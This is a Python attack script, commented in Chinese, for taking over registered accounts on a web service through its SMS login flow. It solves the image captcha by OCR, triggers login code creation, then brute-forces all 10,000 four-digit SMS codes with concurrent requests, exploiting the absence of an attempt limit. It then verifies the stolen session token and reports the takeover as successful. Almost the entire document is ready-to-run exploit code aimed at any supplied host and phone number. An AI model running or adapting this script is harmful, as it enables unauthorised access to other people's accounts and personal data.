#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
短信【登录】分支 4 位验证码零尝试限制 → 已注册手机号账号接管。

链路：
  GET  /api/Exhibitionhall/otherCaptchaByRedis?phone=&rand_id=    -> 4 位纯色数字图 + rand_id
  POST /api/v1/sendsms   {mobile,type=login,sms_verification_code,rand_id} -> 为该号建登录码（不发真短信）
  POST /api/v1/sms_login {mobile,smscode=NNNN}                    -> 200 {"msg":"登录成功","data":{"token":...}}
  GET  /api/v1/my        header: token                            -> 200 {"data":{"uid":...,"mobile":...}}

前提：
  1) 目标可达、匿名可打；
  2) 目标手机号**已注册**（sendsms type=login 返回 200「发送成功」；未注册返回 501「请先注册。」）；
  3) 能离线识别 4 位纯色数字图（ddddocr；纯 PIL 方案见同库 sms-4digit-solidcolor-captcha-ocr-...）；
  4) 图形码答案不消费/可重放（见同库 sms-captcha-answer-not-consumed-client-rand-id-default-1234）。

用法：
  python3 sms_login_brute.py send  https://<HOST> <MOBILE>
  python3 sms_login_brute.py brute https://<HOST> <MOBILE> 0 10000 40
  手动拿到 rid/答案时：直接跑 brute，或用 curl 按 usage 里的 Step2 发码。

判据：响应里不再出现「验证码错误」即为命中；命中后用 /api/v1/my 复核 token 是否真会话。
注意：本机有代理时务必直连（trust_env=False + proxies 置空 / curl --noproxy '*'）。
"""
import sys
import os
import json
import base64
import random
import string
import subprocess
import time
import threading
import concurrent.futures

import requests

OUTDIR = os.environ.get("OUTDIR", ".")
UA = os.environ.get("UA", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                               "(KHTML, like Gecko) Chrome/130.0 Safari/537.36")


def curl(url, data=None):
    """用 curl 直连，避免 requests 环境代理干扰。"""
    cmd = ["curl", "-s", "--noproxy", "*", "-m", "25", "-A", UA, "-w", "\n__HTTP:%{http_code}"]
    if data is not None:
        cmd += ["-X", "POST", "-H", "Content-Type: application/x-www-form-urlencoded",
                "--data", data]
    p = subprocess.run(cmd + [url], capture_output=True)
    raw = p.stdout
    i = raw.rfind(b"\n__HTTP:")
    code = raw[i + 8:].strip().decode() if i >= 0 else "?"
    body = raw[:i] if i >= 0 else raw
    return code, body


def ocr(png_bytes):
    """4 位纯色数字：直接交给 ddddocr，长度不对就抛异常让调用方重取。"""
    import ddddocr
    global _OCR
    try:
        _OCR
    except NameError:
        _OCR = ddddocr.DdddOcr(show_ad=False)
    txt = _OCR.classification(png_bytes)
    digits = "".join(ch for ch in txt if ch.isdigit())
    if len(digits) != 4:
        raise ValueError("ocr failed: %r" % txt)
    return digits


def get_captcha_and_send(base, mobile, typ="login", rounds=6):
    """取码 -> 识别 -> 发码；返回 (status, resp_text, http, rid, ans)。"""
    last = ""
    for r in range(rounds):
        rid = "".join(random.choices(string.ascii_lowercase + string.digits, k=6))
        c, body = curl("%s/api/Exhibitionhall/otherCaptchaByRedis?phone=%s&rand_id=%s"
                       % (base.rstrip("/"), mobile, rid))
        try:
            j = json.loads(body)
            rid_srv = j["data"]["rand_id"]
            png = base64.b64decode(j["data"]["image"].split(",", 1)[1])
        except Exception as e:
            print("[cap] parse err %s http=%s body=%r" % (e, c, body[:160]), flush=True)
            break
        try:
            ans = ocr(png)
        except Exception as e:
            print("[cap] ocr retry: %s" % e, flush=True)
            time.sleep(1.0)
            continue
        form = "mobile=%s&type=%s&sms_verification_code=%s&rand_id=%s" % (mobile, typ, ans, rid_srv)
        c2, b2 = curl("%s/api/v1/sendsms" % base.rstrip("/"), data=form)
        txt = b2.decode("utf-8", "replace")
        print("[sms] rid=%s ans=%s http=%s resp=%s" % (rid_srv, ans, c2, txt[:300]), flush=True)
        last = txt
        if "图形验证码错误" not in txt and "图形验证码已失效" not in txt:
            return ("passed", txt, c2, rid_srv, ans)
        time.sleep(2.5)
    return ("fail", last, None, None, None)


def brute(base, mobile, start, end, workers):
    found = threading.Event()
    lock = threading.Lock()
    stats = {"code_err": 0, "other": 0, "net_err": 0}
    odd = []
    local = threading.local()
    t0 = time.time()

    def sess():
        s = getattr(local, "s", None)
        if s is None:
            s = requests.Session()
            s.trust_env = False          # 忽略环境代理
            local.s = s
        return s

    def one(i):
        if found.is_set():
            return None
        code = "%04d" % i
        try:
            r = sess().post("%s/api/v1/sms_login" % base.rstrip("/"),
                            data={"mobile": mobile, "smscode": code},
                            headers={"User-Agent": UA}, timeout=10,
                            proxies={"http": None, "https": None})
            t = r.text
            hit = ("验证码错误" not in t) and ("验证码不正确" not in t)
            with lock:
                if hit:
                    stats["other"] += 1
                    odd.append((i, code, r.status_code, t[:400]))
                else:
                    stats["code_err"] += 1
            if hit:
                found.set()
                return (i, code, r.status_code, t[:800])
            return None
        except Exception:
            with lock:
                stats["net_err"] += 1
            return None

    with concurrent.futures.ThreadPoolExecutor(max_workers=workers) as ex:
        futs = [ex.submit(one, i) for i in range(start, end)]
        for f in concurrent.futures.as_completed(futs):
            r = f.result()
            if r:
                print("HIT/ODD", r, flush=True)
                if found.is_set():
                    break

    dt = time.time() - t0
    print(json.dumps({"mobile": mobile, "range": [start, end], "workers": workers,
                      "seconds": round(dt, 1), "rps": round((end - start) / max(dt, 0.01), 1),
                      "stats": stats, "odd": odd[:5]}, ensure_ascii=False), flush=True)
    return odd


def verify_token(base, token, mobile):
    """命中后必做：确认 token 是完整会话，而不是一次性/空壳凭据。"""
    r = requests.get("%s/api/v1/my" % base.rstrip("/"),
                     headers={"token": token, "User-Agent": UA}, timeout=10,
                     proxies={"http": None, "https": None})
    print("[my] http=%s body=%s" % (r.status_code, r.text[:400]), flush=True)
    try:
        d = r.json().get("data") or {}
        if str(d.get("mobile")) == str(mobile):
            print("[my] OK uid=%s mobile=%s  -> 接管成立" % (d.get("uid"), d.get("mobile")))
    except Exception:
        pass


if __name__ == "__main__":
    mode = sys.argv[1] if len(sys.argv) > 1 else "send"
    base, mobile = sys.argv[2], sys.argv[3]
    if mode == "send":
        st, txt, c2, rid, ans = get_captcha_and_send(base, mobile, "login")
        print("RESULT", st, c2, txt[:300])
    elif mode == "brute":
        start, end, w = int(sys.argv[4]), int(sys.argv[5]), int(sys.argv[6])
        brute(base, mobile, start, end, w)
